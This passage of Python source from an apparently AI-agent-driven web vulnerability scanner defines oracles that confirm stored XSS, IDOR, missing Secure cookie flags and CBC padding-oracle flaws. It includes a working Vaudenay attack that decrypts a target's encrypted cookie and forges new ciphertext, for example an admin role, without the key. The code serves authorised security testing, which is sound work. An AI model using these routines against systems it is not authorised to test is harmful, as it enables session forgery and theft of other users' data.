        entry = _find_cookie_entry(resp.headers.get("set-cookie", ""), cookie_name)
        if entry is None:
            return OracleResult("not_confirmed", "cookie_missing_secure_flag",
                                f"{cookie_name!r} does not appear in this response's Set-Cookie header at all")
        if _cookie_attr_present(entry, "secure"):
            return OracleResult("not_confirmed", "cookie_missing_secure_flag",
                                f"{cookie_name!r}'s Set-Cookie entry already carries the Secure attribute: {entry!r}")
        seen.append(entry)
    return OracleResult("confirmed", "cookie_missing_secure_flag",
                        f"{cookie_name!r} was set without the Secure attribute, {repeats}/{repeats} times: {seen[-1]!r}")


def stored_xss(store: Callable[[str], Resp], read: Callable[[], Resp], repeats: int = REPEATS) -> OracleResult:
    """`store(payload)` writes a value somewhere the target later renders back (a comment, a profile field, a message) and returns the write's own
    response; `read()` re-reads the page that would render it (a GET of the comment list, the profile view...). A fresh canary tag each repeat, of
    the literal form `<sxXXXXXXXXXX>`, so a surviving open angle bracket cannot be mistaken for ordinary text. Confirmed when the RAW tag (the
    literal `<`) survives unescaped in `read()`'s body every time: a page that HTML-encodes output would show `&lt;sx...&gt;` instead, which never
    matches the raw form, so an escaping target makes this abstain rather than earn a false positive - the same discipline `reflection` uses,
    extended across a store-then-read-back round trip instead of one request. Also like `reflection`: if the read-back response declares a
    `Content-Type` that is not HTML, this abstains rather than confirm - a raw tag sitting in a JSON or plain-text body is not rendered by a
    browser (a page that later inserts that JSON value into the DOM is a different finding, outside what this round trip observed). Idea from
    pentest-ai (MIT, 0xSteph/pentest-ai `engine/oracles.py` `_build_stored_xss_oracle`: a literal canary that must survive unescaped on
    read-back, with an escaped twin making the check abstain), rewritten here over secai's own `send`/`Resp` oracle shape."""
    for _ in range(repeats):
        tag = canary()
        payload, escaped = f"<{tag}>", f"&lt;{tag}&gt;"
        w = store(payload)
        if not 200 <= w.status < 300:
            return OracleResult("not_confirmed", "stored_xss", f"the write was refused (status {w.status}); nothing to read back")
        r = read()
        if payload not in r.text:
            if escaped in r.text:
                return OracleResult("not_confirmed", "stored_xss", "the value is stored and rendered back, but HTML-escaped: the raw tag never survives")
            return OracleResult("not_confirmed", "stored_xss", "the canary does not appear at all on read-back: nothing shows it was stored, or this read does not show this field")
        media = _non_html_media(r)
        if media:
            return OracleResult("not_confirmed", "stored_xss",
                                f"the raw tag comes back on read-back but the response is `{media}`, which a browser does not render as HTML "
                                "(a page that inserts it later is a different finding)")
    return OracleResult("confirmed", "stored_xss",
                        f"a fresh `<tag>` canary survived unescaped on read-back, {repeats}/{repeats} times: the value is stored and rendered without HTML-encoding")


def sequential_idor(read: Callable[[str], Resp], ids: list, repeats: int = 1,
                    anon_read: Callable[[str], Resp] | None = None) -> OracleResult:
    """`read(id)` re-sends the SAME request (same identity, same session) varying only `id`, for each id in `ids` - ids the hypothesis believes
    belong to OTHER accounts, reached by walking an object-id path segment or parameter the caller never proved it owns. Confirmed when at least
    two different ids both answer 2xx with bodies that genuinely differ from one another (not the same shell, not the same not-found page, not
    the caller's own unchanged record repeated): one session reading two or more distinct private records is broken object-level authorization,
    whatever those records are. Fewer than two such ids, or two 2xx answers that read alike, is not confirmed - a target that denies or redirects
    the others, or always hands back the caller's own record regardless of `id`, is not shown broken by this. Idea from pentest-ai (MIT,
    0xSteph/pentest-ai `engine/oracles.py` `_build_sequential_idor_oracle`: a single session walking sequential ids, confirmed only by DISTINCT
    identity-bearing records coming back, never by status codes alone), rewritten here over secai's own `send`/`Resp` oracle shape: distinctness
    is read via `differs()` on the raw response instead of parsing an identity field out of a known schema, so it needs no assumption about what
    the response looks like. `differs()`'s normal bar (>=3 distinct words or >=10% length) is tuned for a page that moves a little on its own; a
    compact, static JSON record (e.g. `{"id":2,"amount":1.5,"item":"Pen"}` next to `{"id":1,"amount":10.0,"item":"Book"}`) can legitimately differ
    by only one or two short/numeric tokens, below that bar, and would otherwise be missed - found measuring this oracle against a real app, not
    a synthetic one: samples/vuln_shop's own `/invoices/<id>` reads exactly this way. So when EVERY id's response is itself static (each re-read
    once, byte-identical to its first read), the same "no noise to confuse, any word change counts" rule `sql_boolean`/`xpath_injection` apply to
    a static page applies here too - checked for every id, not just one representative, since a page that happens to be static for one id and
    noisy for another would otherwise make an unverified pair look like distinct records by chance."""
    if len(ids) < 2:
        raise ValueError("sequential_idor needs at least two ids to compare")
    hits: list[tuple[str, Resp]] = []
    for _ in range(max(1, repeats)):
        hits = [(i, r) for i, r in ((i, read(i)) for i in ids) if 200 <= r.status < 300 and r.text]
        if len(hits) < 2:
            return OracleResult("not_confirmed", "sequential_idor", f"fewer than two of {len(ids)} ids answered with a real 2xx record")

        def _pairs_differ(word_noise: int) -> bool:
            return any(_differs_by(hits[i][1], hits[j][1], LENGTH_RATIO, word_noise) for i in range(len(hits)) for j in range(i + 1, len(hits)))

        def _all_static() -> bool:
            return all(again.status == r.status and again.text == r.text for i, r in hits for again in (read(i),))
        if _pairs_differ(0):
            continue
        if _all_static() and _pairs_differ(-1):
            continue
        return OracleResult("not_confirmed", "sequential_idor", "every id that did answer reads alike: this does not show distinct private records were read")
    if anon_read is not None:
        # Control (added 2026-12-07): records anyone can read without logging in (a product page) are public, not
        # private - distinct content per id alone confirmed those as IDOR.
        for i, r in hits:
            a = anon_read(i)
            if 200 <= a.status < 300 and a.text and not differs(r, a):
                return OracleResult("not_confirmed", "sequential_idor",
                                    f"id {i} answers the same without logging in: these records are public, not another account's private data")
    return OracleResult("confirmed", "sequential_idor",
                        f"the same session read {len(hits)} of {len(ids)} ids with pairwise-distinct 2xx content"
                        + (" that an anonymous request does not get" if anon_read is not None else "")
                        + ": one account can read other accounts' private records")


def _pkcs7_pad(data: bytes, block_size: int) -> bytes:
    pad_len = block_size - (len(data) % block_size) or block_size
    return data + bytes([pad_len]) * pad_len


def _pkcs7_strip(data: bytes, block_size: int) -> bytes | None:
    """None when `data` is not validly PKCS7-padded (a decrypt that recovered garbage, or a block_size the
    attack guessed wrong) - never raises, since a caller may be reporting partial, possibly-wrong recovery."""
    if not data or len(data) % block_size != 0:
        return None
    pad_len = data[-1]
    if pad_len == 0 or pad_len > block_size or pad_len > len(data) or data[-pad_len:] != bytes([pad_len]) * pad_len:
        return None
    return data[:-pad_len]


class _BudgetExhausted(Exception):
    """Raised the instant the decrypt/forge request budget would be exceeded - never let a caller mistake a
    budget cut-off partway through a byte for a real (wrong) plaintext byte."""


def _vaudenay_decrypt_block(oracle: Callable[[bytes], bool], block_size: int, budget: list[int]) -> bytes:
    """The classic CBC padding-oracle byte-at-a-time attack (Vaudenay 2002), against ONE target block.
    `oracle(prev_candidate)` -> True if the 2-block message `prev_candidate + target` (target is closed over by
    the caller, see `_oracle_for`) has valid PKCS7 padding, by the SAME differential signal `padding_oracle`'s
    own single-byte confirm step already established (see `_oracle_for`). Returns I = D_k(target), the raw
    per-byte intermediate value - XOR it with the REAL preceding ciphertext block to recover plaintext, or with
    a CHOSEN block to forge a new ciphertext that decrypts to it (`_vaudenay_forge`). `budget` is a 1-element
    list used as a shared, mutable request counter across a whole multi-block attack; raises _BudgetExhausted
    the instant it would be exceeded, rather than silently stopping mid-byte with a half-determined value.
    No real key, no real block cipher is ever touched by this function or its production caller - it is a
    pure black-box attack on the CBC/PKCS7 structure, which is exactly why the budget is the real cost here,
    not any cryptographic difficulty."""
    intermediate = bytearray(block_size)
    for pad in range(1, block_size + 1):
        j = block_size - pad                      # byte position, counting back from the end of the block
        prev = bytearray(block_size)
        for k in range(j + 1, block_size):
            prev[k] = intermediate[k] ^ pad        # force the already-recovered tail to decrypt to the padding value `pad`
        found = None
        for g in range(256):
            if budget[0] <= 0:
                raise _BudgetExhausted()
            budget[0] -= 1
            prev[j] = g
            if not oracle(bytes(prev)):
                continue
            if pad == 1:          # classic false-positive: a byte further back also happening to look like "...\x02\x02"
                if budget[0] <= 0:
                    raise _BudgetExhausted()
                budget[0] -= 1
                probe = bytearray(prev)
                probe[j - 1] ^= 0xFF               # a REAL pad=1 hit stays valid no matter what an earlier byte is
                if not oracle(bytes(probe)):
                    continue
            found = g
            break
        if found is None:
            raise ValueError(f"no valid-padding candidate found for byte position {j} (forcing pad {pad}) - the oracle signal may not be reliable here")
        intermediate[j] = found ^ pad
    return bytes(intermediate)


def _vaudenay_decrypt(oracle_for: Callable[[bytes], Callable[[bytes], bool]], raw: bytes, block_size: int,
                      budget: list[int]) -> tuple[list[bytes | None], bool]:
    """`raw` = IV + C1..Cn. Decrypts every ciphertext block independently, from the LAST one backward (not
    because later bytes matter more, but so a budget cut-off leaves a clean, honestly-labelled SUFFIX of real
    bytes rather than an arbitrary, possibly-wrong mix). Returns (one entry per ciphertext block after the IV,
    in original order - None where the budget ran out before that block was reached; a None can only ever be a
    PREFIX of this list, never appear after a real entry, since recovery runs backward), and whether every
    block was recovered. Never returns a guessed or partially-determined byte for a block the budget cut off
    midway - that block's entry is None, not a wrong value."""
    blocks = [raw[i:i + block_size] for i in range(0, len(raw), block_size)]
    plaintext: list[bytes | None] = [None] * (len(blocks) - 1)
    for i in range(len(blocks) - 1, 0, -1):
        try:
            intermediate = _vaudenay_decrypt_block(oracle_for(blocks[i]), block_size, budget)
        except _BudgetExhausted:
            return plaintext, False
        plaintext[i - 1] = bytes(a ^ b for a, b in zip(intermediate, blocks[i - 1]))
    return plaintext, True


def _vaudenay_forge(oracle_for: Callable[[bytes], Callable[[bytes], bool]], plaintext: bytes, block_size: int,
                    budget: list[int], rng: Callable[[int], bytes]) -> bytes:
    """Encrypts `plaintext` (already PKCS7-padded by the caller) into IV+ciphertext that decrypts to it under
    the target's own key, with no key ever read or guessed - the same oracle, run in reverse. Builds backward:
    a random trailing block stands in for the final ciphertext block, then each earlier block is derived as
    that block's intermediate value XOR the chosen plaintext for the position after it."""
    if len(plaintext) % block_size != 0:
        raise ValueError("plaintext must already be PKCS7-padded to a block_size multiple")
    blocks = [plaintext[i:i + block_size] for i in range(0, len(plaintext), block_size)]
    forged = [rng(block_size)]
    for p in reversed(blocks):
        intermediate = _vaudenay_decrypt_block(oracle_for(forged[0]), block_size, budget)
        forged.insert(0, bytes(a ^ b for a, b in zip(intermediate, p)))
    return b"".join(forged)


def padding_oracle(send: Callable[[str], Resp], cookie: str, block_size: int = 16, tries: int = 64, repeats: int = REPEATS,
                   full_decrypt: bool = False, forge_plaintext: bytes | None = None, max_oracle_requests: int = 4096) -> OracleResult:
    """`send(value)` resends the SAME request with `value` replacing `cookie` wherever it travels (a cookie, a token) and returns the
    response. `cookie` is the value as the target actually issued it: base64 of an IV (one block) followed by CBC ciphertext - a common
    home-grown "encrypt a value into a cookie/token" scheme (CWE-310, rolling your own crypto). The classic CBC padding-oracle attack
    needs no key: flipping one byte of the block immediately BEFORE the last changes, through CBC chaining, exactly the LAST byte of the
    FINAL block's plaintext on decryption, nothing else - so most of the 256 possible byte values there (up to 255 of 256) break that
    block's PKCS7 padding, and the rare remaining ones leave it looking valid (garbage plaintext, but padding-shaped). A server that
    answers those two cases differently at all - a distinct "bad padding" message, or merely a different status, length or body versus a
    decrypt-then-compare mismatch - gives an attacker the one bit per request Vaudenay's attack needs to recover the whole plaintext
    without ever knowing the key; one that answers identically either way is not vulnerable to THIS attack, whatever else is wrong with
    rolling its own crypto. `tries` distinct single-byte values are tried at that one position (which value breaks padding and which
    does not cannot be predicted without the key, so this samples rather than searches); confirmed only when at least one tried value
    answers like the untampered cookie AND at least one answers differently, and each of those two outcomes repeats on a second try of
    the SAME value - not network noise, a real content-dependent fork at decryption. Finding no split in `tries` samples is
    `not_confirmed`, never proof the check is safe: the rare valid-padding byte (on average 1 of 256) may simply not have been among
    the ones tried this time.

    `full_decrypt=True` (opt-in): once confirmed, recover the REAL plaintext of every ciphertext block of
    `cookie` itself (Vaudenay's full byte-at-a-time attack, generalized here past the single confirming byte),
    in `OracleResult.artifact['decrypted']` - still no key ever touched. `forge_plaintext` (opt-in, bytes):
    additionally mint a BRAND NEW valid ciphertext that decrypts to chosen plaintext under the target's own
    key, in `artifact['forged_value']` (base64, ready to send as a new cookie/token value) - this is the other
    direction of the same attack (encrypt without the key), e.g. to forge `role=admin` into a home-grown
    encrypted session value once its shape is known from a decrypt. Both share one hard, explicit budget,
    `max_oracle_requests` (default 4096; spent from the scan's own request budget, not a separate pool - raise
    `--max-requests` deliberately before asking for this). A budget cut-off during `full_decrypt` returns
    whatever trailing blocks were fully recovered, honestly marked incomplete, never a guessed byte; one during
    `forge_plaintext` returns no forged value at all, never a wrong one - every block of a forgery depends on
    the one decrypted after it, so a forgery cannot be partially right."""
    try:
        raw = base64.b64decode(cookie, validate=True)
    except Exception:
        return OracleResult("not_confirmed", "cbc_padding_oracle", "the value is not base64: not the IV+ciphertext shape this check targets")
    if len(raw) < 2 * block_size or len(raw) % block_size != 0:
        return OracleResult("not_confirmed", "cbc_padding_oracle",
                            f"decoded to {len(raw)} bytes, not at least two full {block_size}-byte blocks (an IV plus one ciphertext block): "
                            "too short to tamper safely")
    pos = len(raw) - block_size - 1          # the byte that controls only the final block's LAST plaintext byte on decryption
    base_resp = send(cookie)
    seen: dict[int, Resp] = {}
    for mask in range(1, tries + 1):
        tampered = bytearray(raw)
        tampered[pos] ^= mask & 0xFF
        seen[mask] = send(base64.b64encode(bytes(tampered)).decode())
    like_base = [m for m, r in seen.items() if not differs(base_resp, r)]
    unlike_base = [m for m, r in seen.items() if differs(base_resp, r)]
    if not like_base or not unlike_base:
        return OracleResult("not_confirmed", "cbc_padding_oracle",
                            f"{tries} single-byte tampers at the same position all answered the "
                            f"{'same way as' if like_base else 'differently from'} the untampered cookie: no split observed in this sample")
    for mask in (like_base[0], unlike_base[0]):
        tampered = bytearray(raw)
        tampered[pos] ^= mask & 0xFF
        again = send(base64.b64encode(bytes(tampered)).decode())
        if differs(seen[mask], again):
            return OracleResult("not_confirmed", "cbc_padding_oracle", "the same single-byte tamper answered differently on a second try: not a reliable signal")
    detail = (f"of {tries} single-byte flips tried at one position just before the final ciphertext block, {len(like_base)} answered "
             f"like the untampered cookie and {len(unlike_base)} answered differently, both outcomes reproducible on a second try: "
             "decryption reveals whether that block's padding is valid, enough to recover the plaintext one byte at a time without the key")
    artifact: dict = {}
    if full_decrypt or forge_plaintext is not None:
        # Confirming the split already proved the oracle works at this ONE byte position; the full attack reuses
        # that exact signal (the two response archetypes `seen` already captured - no new calibration request
        # needed) to classify arbitrary 2-block messages as valid/invalid padding at any position, for any
        # content - this is the only thing that makes the full Vaudenay attack (recover every block, or forge a
        # brand new ciphertext) possible without ever touching a key. Expensive: up to 256, on average ~128,
        # oracle requests PER BYTE (tries stop at the first valid hit) - `max_oracle_requests` is a hard, shared
        # budget across everything this call does; it is spent from the scan's own request budget like any
        # other request, so raise --max-requests deliberately before asking for this, never assume it is free.
        valid_sig, invalid_sig = seen[like_base[0]], seen[unlike_base[0]]

        def oracle_for(target: bytes) -> Callable[[bytes], bool]:
            def classify(prev_candidate: bytes) -> bool:
                resp = send(base64.b64encode(prev_candidate + target).decode())
                return not differs(valid_sig, resp)        # closer to the known-valid archetype than not: treat as valid
            return classify

        budget = [max(0, max_oracle_requests)]
        if full_decrypt:
            per_block, complete = _vaudenay_decrypt(oracle_for, raw, block_size, budget)
            recovered = [b for b in per_block if b is not None]
            joined = b"".join(recovered)
            artifact["decrypt_complete"] = complete
            if complete:
                unpadded = _pkcs7_strip(joined, block_size)
                artifact["decrypted"] = unpadded.decode("utf-8", "replace") if unpadded is not None else None
                artifact["decrypted_hex"] = joined.hex()
                if unpadded is None:
                    artifact["decrypt_note"] = "recovered bytes did not end in valid PKCS7 padding - block_size may be wrong, or something else went wrong"
            else:
                artifact["decrypted_partial_hex"] = joined.hex()
                artifact["decrypt_note"] = (f"budget exhausted after recovering the last {len(recovered)} of {len(per_block)} plaintext block(s) - "
                                            "the missing leading block(s) are not guessed, not included; raise max_oracle_requests to recover them")
        if forge_plaintext is not None:
            try:
                forged = _vaudenay_forge(oracle_for, _pkcs7_pad(forge_plaintext, block_size), block_size, budget, os.urandom)
                artifact["forged_value"] = base64.b64encode(forged).decode()
            except _BudgetExhausted:
                artifact["forge_note"] = "budget exhausted before the forged ciphertext could be completed - no partial or wrong value returned"
    return OracleResult("confirmed", "cbc_padding_oracle", detail, artifact=artifact)


KINDS = ("reflection", "sql_boolean", "cross_identity_read", "cross_identity_write", "missing_role_check", "csrf_missing", "race_condition", "boundary_value_accepted",
         "insecure_deserialization", "template_injection", "open_redirect", "path_traversal", "command_injection", "xxe", "xpath_injection", "ssrf",
         "jwt_signature_not_verified", "jwt_weak_key_forgery", "graphql_introspection", "graphql_mutation_over_get", "trusted_header_bypass",
         "host_header_poisoning", "mass_assignment", "stored_xss", "sequential_idor", "padding_oracle", "path_traversal_known_file",
         "cookie_missing_secure_flag", "yaml_deserialization", "sensitive_data_exposure")


# The single CWE each oracle kind proves, for code that must name a weakness class without a model in the loop -
# chiefly the confirmed-but-not-reported rescue (secai/dynamic_scan.py), which turns an oracle confirmation the
# model never submitted into a finding and needs its CWE. Chosen to describe what the ORACLE actually proves;
# host_header_poisoning maps to the open-redirect/link-poisoning consequence (CWE-601) it demonstrates.
KIND_CWE = {
    "reflection": "CWE-79", "stored_xss": "CWE-79", "sql_boolean": "CWE-89", "xpath_injection": "CWE-643",
    "command_injection": "CWE-78", "path_traversal": "CWE-22", "path_traversal_known_file": "CWE-22",
    "xxe": "CWE-611", "ssrf": "CWE-918", "template_injection": "CWE-94", "insecure_deserialization": "CWE-502",
    "open_redirect": "CWE-601", "host_header_poisoning": "CWE-601", "cross_identity_read": "CWE-639",
    "cross_identity_write": "CWE-639", "sequential_idor": "CWE-639", "missing_role_check": "CWE-862",
    "csrf_missing": "CWE-352", "race_condition": "CWE-362", "boundary_value_accepted": "CWE-20",
    "mass_assignment": "CWE-915", "trusted_header_bypass": "CWE-290", "padding_oracle": "CWE-347",
    "jwt_signature_not_verified": "CWE-347", "jwt_weak_key_forgery": "CWE-347",
    "graphql_introspection": "CWE-200", "graphql_mutation_over_get": "CWE-352",
    "cookie_missing_secure_flag": "CWE-614", "yaml_deserialization": "CWE-502",
    "sensitive_data_exposure": "CWE-200",
}
assert set(KIND_CWE) == set(KINDS), "KIND_CWE must cover exactly the oracle KINDS"


def _same_path(a: str, b: str) -> bool:
    """Two request paths name the same endpoint: query string, fragment and a trailing slash ignored."""
    def bare(p: str) -> str:
        return (p or "").split("#", 1)[0].split("?", 1)[0].rstrip("/")
    return bare(a) == bare(b)


def payload_context(args: dict, http, param: str, path: str) -> tuple[dict, bool]:
    """The sibling fields and form-encoding a PAYLOAD-IN-PARAM oracle send (reflection, sql_boolean, the injection
    kinds, stored_xss's store side...) should carry BESIDES the payload itself, so the request the oracle sends is
    a real, accepted one and not a stripped stub.

    Two sources, explicit first:
      - an agent-supplied `body`/`form` on the call (its own fields minus `param`, which the payload replaces);
      - otherwise INFERRED from this scan's own history: the richest earlier request to the SAME route that itself
        carried `param` (`http.specs`, kept by TargetHTTP.record). A login SQLi probe names param=username and
        nothing else; a bare {username: "' OR 1=1"} 400s for the missing password, and sql_boolean then reads 'no
        TRUE/FALSE pair' on a genuinely injectable login (measured on vuln_shop V03 / DeepSeek 2026-12-14). The
        agent has almost always already logged in successfully at that route, so its own earlier request shows
        which sibling fields (password) and encoding (form) the route needs; reuse them. Picking the richest such
        request (most fields), not the latest, means the full login wins over the very stub this repairs.

    Never overrides the payload parameter itself, and returns ({}, explicit form flag) when no history helps - so
    a GET endpoint whose only input is the param (DSVW's `?v=`) is unaffected: its prior sends carry no dict body."""
    explicit = args.get("body")
    if isinstance(explicit, dict) and explicit:
        return {k: v for k, v in explicit.items() if k != param}, bool(args.get("form"))
    if not param or "form" in args:
        return {}, bool(args.get("form"))
    best = None
    for spec in getattr(http, "specs", {}).values():
        b = spec.get("body")
        if isinstance(b, dict) and param in b and _same_path(spec.get("path", ""), path):
            # richest wins: the full login (username+password) over the very stub this repairs ({username} alone),
            # but a one-field form endpoint (qty, comment) still matches - its value to us is the form-encoding,
            # not a sibling field, so no minimum-field bar.
            if best is None or len(b) > len(best.get("body") or {}):
                best = spec
    if best is not None:
        return {k: v for k, v in best["body"].items() if k != param}, bool(best.get("as_form"))
    return {}, bool(args.get("form"))


def oracle_tool(http):
    """`run_oracle`: the agent names the hypothesis and the request template; code sends payload and control through the same budgeted, logged,
    scope-fixed transport as `http_request` (each request gets an id the finding can cite). Returns the verdict and the ids."""
    from .agent import Tool, _schema, validate_header_name
    from .llm import wrap_artifact

    def call(identity: str, method: str, path: str, params: dict, ids: list[str], headers: dict | None = None, as_form: bool = False,
             cookie: dict[str, str] | None = None) -> Resp:
        http._login(identity)
        query, body = (params, None) if method == "GET" else ({}, params)
        headers = headers or {}
        out = http._send(identity, method, path, headers, query, body, as_form=as_form, cookie_override=cookie)
        status, text = out["status"], out["body"]
        # cookie/as_form are kept on the spec (not just used for the send) so a LATER full re-send - the
        # module 5b retester, secai/retester.py - can reproduce a padding_oracle/JWT-header tamper exactly,
        # not just an ordinary http_request; TargetHTTP's own same-run replay() still only ever resends
        # GET/HEAD and ignores these, so this adds no behavior there.
        ids.append(http.record(out, {"identity": identity, "method": method, "path": path, "headers": headers, "query": query, "body": body,
                                     "as_form": as_form, "cookie": cookie}))
        return Resp(status, text, {str(k).lower(): str(v) for k, v in (out.get("headers") or {}).items()})

    def _jwt_sender(args: dict, who: str, method: str, path: str, ids: list[str]) -> Callable[[str], Resp]:
        """How a JWT oracle sends one token: in a header (`header`/`scheme`, default Authorization: Bearer) or, with
        `cookie_name`, as that cookie next to the identity's other session cookies. A header named Cookie or Host is
        refused: the transport always sends its own, so such a token never reached the target (found 2026-12-07)."""
        cookie_name = str(args.get("cookie_name", "")).strip()
        if cookie_name:
            validate_header_name(cookie_name)      # a cookie name is an RFC 6265 token, the same charset

            def send(t: str) -> Resp:
                http._login(who)
                with http._lock:
                    jar = dict(http._cookies.get(who, {}))
                jar[cookie_name] = t
                return call(who, method, path, {}, ids, cookie=jar)
            return send
        header, scheme = str(args.get("header", "Authorization")), str(args.get("scheme", "Bearer"))
        validate_header_name(header)
        if header.lower() in ("cookie", "host"):
            raise ValueError(f"header {header!r} cannot carry the token: the transport always sends its own {header}. "
                             "For a token kept in a cookie, pass cookie_name (e.g. \"token\") instead of header/scheme")
        return lambda t: call(who, method, path, {}, ids, {header: f"{scheme} {t}".strip()})

    def call_raw(identity: str, method: str, path: str, raw: bytes, content_type: str, ids: list[str]) -> Resp:
        http._login(identity)
        out = http._send(identity, method, path, {}, {}, None, raw=raw, content_type=content_type)
        status, text = out["status"], out["body"]
        ids.append(http.record(out, {"identity": identity, "method": method, "path": path, "headers": {}, "query": {}, "body": None,
                                     "raw": base64.b64encode(raw).decode(), "content_type": content_type}))
        return Resp(status, text, {str(k).lower(): str(v) for k, v in (out.get("headers") or {}).items()})

    def handler(args: dict) -> str:
        kind = str(args.get("kind", ""))
        method = str(args.get("method", "GET")).upper()
        path, param = str(args.get("path", "")), str(args.get("param", ""))
        who = str(args.get("identity", "none"))
        other = str(args.get("other_identity", ""))
        users = ["none", *http.seed.get("users", {})]
        if who not in users or (other and other not in users):
            raise ValueError(f"identity must be one of {users}")
        ids: list[str] = []
        # Sibling fields + form-encoding a payload-in-param send must carry so it is a real, accepted request
        # (e.g. a login SQLi probe needs the password field and form encoding, not username alone). Explicit
        # `body`/`form` on the call, else inferred from this scan's own earlier request to the same route.
        sib, sib_form = payload_context(args, http, param, path)
        def _pp(v, _sib=sib):  # noqa: E731 - params for one payload-in-param send: the payload plus the siblings
            return {**_sib, param: v}
        if kind == "reflection":
            res = reflection(lambda v: call(who, method, path, _pp(v), ids, as_form=sib_form))
        elif kind == "sql_boolean":
            res = sql_boolean(lambda v: call(who, method, path, _pp(v), ids, as_form=sib_form), str(args.get("base_value", "1")))
        elif kind == "boundary_value_accepted":
            boundary_value = str(args.get("boundary_value", ""))
            if not boundary_value:
                raise ValueError("boundary_value_accepted needs boundary_value (a value that should violate whatever implicit rule this "
                                  "parameter should enforce - negative, zero, far past a stated limit) and base_value (a normal, in-range "
                                  "value the hypothesis assumes is fine; default '1')")
            res = boundary_value_accepted(lambda v: call(who, method, path, _pp(v), ids, as_form=sib_form), str(args.get("base_value", "1")), boundary_value)
        elif kind in ("template_injection", "open_redirect", "path_traversal", "command_injection"):
            fn = {"template_injection": template_injection, "open_redirect": open_redirect, "path_traversal": path_traversal, "command_injection": command_injection}[kind]
            res = fn(lambda v: call(who, method, path, _pp(v), ids, as_form=sib_form))
        elif kind == "path_traversal_known_file":
            target_path, marker = str(args.get("target_path", "")), str(args.get("marker", ""))
            if not target_path or not marker:
                raise ValueError("path_traversal_known_file needs target_path (a file you already know is real, found "
                                  "some other way, never the file this traversal is hypothesised to reach blind) and "
                                  "marker (a literal snippet you already know its content holds)")
            res = path_traversal_known_file(lambda v: call(who, method, path, _pp(v), ids, as_form=sib_form), target_path, marker)
        elif kind == "xxe":
            res = xxe(lambda v: call(who, method, path, _pp(v), ids, as_form=sib_form))
        elif kind == "xpath_injection":
            res = xpath_injection(lambda v: call(who, method, path, _pp(v), ids, as_form=sib_form), str(args.get("base_value", "a")))
        elif kind == "ssrf":
            ports = [int(args["port"])] if args.get("port") else ([int(http.port)] if getattr(http, "port", None) else [])
            if not ports:
                raise ValueError("ssrf needs port (the port the target app listens on, from its manifest)")
            home = call(who, "GET", str(args.get("home_path", "/")), {}, ids)
            res = ssrf(lambda v: call(who, method, path, {param: v}, ids), home, ports)
        elif kind == "jwt_signature_not_verified":
            token = str(args.get("token", ""))
            if not token:
                raise ValueError("jwt_signature_not_verified needs token (a JWT you got from a login response) and path (an endpoint that needs it)")
            res = jwt_signature_not_verified(_jwt_sender(args, who, method, path, ids), token)
        elif kind == "jwt_weak_key_forgery":
            token, claims = str(args.get("token", "")), args.get("claims")
            if not token or not isinstance(claims, dict) or not claims:
                raise ValueError("jwt_weak_key_forgery needs token (a JWT you got from a login response), path, and claims (a JSON object, e.g. {\"sub\": \"admin\"})")
            res = jwt_weak_key_forgery(_jwt_sender(args, who, method, path, ids), token, claims)
        elif kind in ("missing_role_check", "csrf_missing"):
            verify_path = str(args.get("verify_path", ""))
            if not verify_path:
                raise ValueError(f"{kind} needs verify_path (a real request that reads back the state the action should have "
                                  "changed - a GET by default, but verify_method/verify_body/verify_form if the only observable effect "
                                  "needs a different request, e.g. POST /login to see whether a deleted user can still log in)")
            verify_identity = str(args.get("verify_identity", who))
            if verify_identity not in users:
                raise ValueError(f"verify_identity must be one of {users}")
            verify_method = str(args.get("verify_method", "GET")).upper()
            verify_body = args.get("verify_body") or {}
            verify_as_form = bool(args.get("verify_form"))
            read_state = lambda: call(verify_identity, verify_method, verify_path, verify_body, ids, as_form=verify_as_form)  # noqa: E731
            body = args.get("body") or {}
            if kind == "missing_role_check":
                res = missing_role_check(read_state, lambda: call(who, method, path, body, ids, as_form=bool(args.get("form"))), read_state)
            else:
                forged = f"https://{canary()}.example"
                res = csrf_missing(read_state,
                                   lambda: call(who, method, path, body, ids, {"Origin": forged, "Referer": forged + "/"}, as_form=bool(args.get("form"))),
                                   read_state)
        elif kind == "race_condition":
            control_body = args.get("control_body")
            if not isinstance(control_body, dict) or not control_body:
                raise ValueError("race_condition needs control_body (a JSON object for a request KNOWN to be already rejected - an "
                                  "already-used code, a depleted balance - so the oracle has a real example of what rejected looks like)")
            control_path = str(args.get("control_path", "")) or path
            body, as_form = args.get("body") or {}, bool(args.get("form"))
            parallel = max(2, min(int(args.get("parallel") or DEFAULT_RACE_PARALLEL), 30))
            res = race_condition(lambda: call(who, method, path, body, ids, as_form=as_form),
                                 lambda: call(who, method, control_path, control_body, ids, as_form=as_form), parallel)
        elif kind == "insecure_deserialization":
            content_type = str(args.get("content_type", "application/octet-stream"))
            res = insecure_deserialization(lambda payload: call_raw(who, method, path, payload, content_type, ids))
        elif kind == "yaml_deserialization":
            # Deliver the YAML three ways, the caller's choice: file_field = a multipart upload (e.g. vulnerable_flask_app's
            # /yaml_hammer reads request.files['file']); param = an ordinary body/query parameter; otherwise a raw body.
            file_field = str(args.get("file_field", "")).strip()
            m = (method if method != "GET" else "POST")

            def send_yaml(text: str, _m=m, _ff=file_field) -> Resp:
                if _ff:
                    boundary = "----secaiYAML" + canary()
                    filename = str(args.get("filename", "payload.yaml"))
                    body = (f"--{boundary}\r\nContent-Disposition: form-data; name=\"{_ff}\"; filename=\"{filename}\"\r\n"
                            "Content-Type: application/x-yaml\r\n\r\n").encode() + text.encode() + f"\r\n--{boundary}--\r\n".encode()
                    return call_raw(who, _m, path, body, f"multipart/form-data; boundary={boundary}", ids)
                if param:
                    return call(who, _m, path, {param: text}, ids)
                return call_raw(who, _m, path, text.encode(), str(args.get("content_type", "application/x-yaml")), ids)
            res = yaml_deserialization(send_yaml)
        elif kind == "sensitive_data_exposure":
            # A read oracle needs the caller's credential to reach a protected record. The identity's own token/cookies ride
            # along automatically (via `who`); additionally honour an explicit `headers` the agent presents - e.g. a forged
            # JWT for a route whose signature is not verified - so the check reaches the record however the agent holds auth.
            raw_headers = args.get("headers") or {}
            if not isinstance(raw_headers, dict):
                raise ValueError("sensitive_data_exposure: headers must be an object of header-name to value")
            for h in raw_headers:
                validate_header_name(str(h))
            hdrs = {str(k): str(v) for k, v in raw_headers.items()}
            params = {param: args["value"]} if param and args.get("value") is not None else {}
            res = sensitive_data_exposure(lambda: call(who, method, path, params, ids, hdrs or None),
                                          marker=str(args.get("marker", "")))
        elif kind == "graphql_introspection":
            res = graphql_introspection(lambda q: call(who, "POST", path, {"query": q}, ids))
        elif kind == "graphql_mutation_over_get":
            res = graphql_mutation_over_get(lambda q: call(who, "GET", path, {"query": q}, ids))
        elif kind == "cross_identity_read":
